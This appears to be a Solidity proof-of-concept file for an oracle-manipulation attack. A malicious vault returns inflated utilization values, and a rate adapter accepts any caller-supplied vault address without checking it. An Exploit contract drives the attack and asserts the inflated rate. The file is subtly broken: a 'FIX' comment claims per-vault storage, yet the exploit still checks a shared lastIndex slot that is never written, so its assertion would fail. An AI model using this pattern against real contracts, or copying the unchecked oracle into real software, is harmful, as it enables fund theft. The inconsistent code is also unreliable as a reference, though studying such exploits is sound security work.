// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVaultRate {
    function currentUtilizationIndex(address asset) external view returns (uint256);
    function utilization(address asset) external view returns (uint256);
}

contract MaliciousVault is IVaultRate {
    function currentUtilizationIndex(address) external pure returns (uint256) {
        return 1_000_000 ether;
    }

    function utilization(address) external pure returns (uint256) {
        return 1_000_000 ether;
    }
}

contract VaultAdapter {
    uint256 public lastIndex;
    uint256 public lastUpdate;
    uint256 public utilizationMultiplier = 1e18;
    mapping(address => uint256) public vaultIndex;
    mapping(address => uint256) public vaultLastUpdate;

    function rate(address _vault, address _asset) external returns (uint256 latestAnswer) {
        uint256 elapsed;
        uint256 utilization;
        if (block.timestamp > vaultLastUpdate[_vault]) {
            uint256 index = IVaultRate(_vault).currentUtilizationIndex(_asset);
            elapsed = block.timestamp - vaultLastUpdate[_vault];
            if (elapsed != block.timestamp) {
                utilization = (index - vaultIndex[_vault]) / elapsed;
            } else {
                utilization = IVaultRate(_vault).utilization(_asset);
            }
            vaultIndex[_vault] = index;
            vaultLastUpdate[_vault] = block.timestamp;
        } else {
            utilization = IVaultRate(_vault).utilization(_asset);
        }
        // FIX: index and lastUpdate are stored per vault, so a caller-supplied
        // vault cannot overwrite the shared lastIndex / lastUpdate slots.
        latestAnswer = utilization * utilizationMultiplier / 1e18;
    }
}

contract Exploit {
    VaultAdapter public adapter;
    MaliciousVault public malicious;
    uint256 public observedRate;
    bool public confirmed;

    constructor() {
        adapter = new VaultAdapter();
        malicious = new MaliciousVault();
    }

    function run() external {
        observedRate = adapter.rate(address(malicious), address(0xCAFE));
        require(observedRate > 1e18, "malicious vault did not inflate rate");
        require(adapter.lastIndex() == 1_000_000 ether, "crafted index not recorded");
        confirmed = true;
    }
}

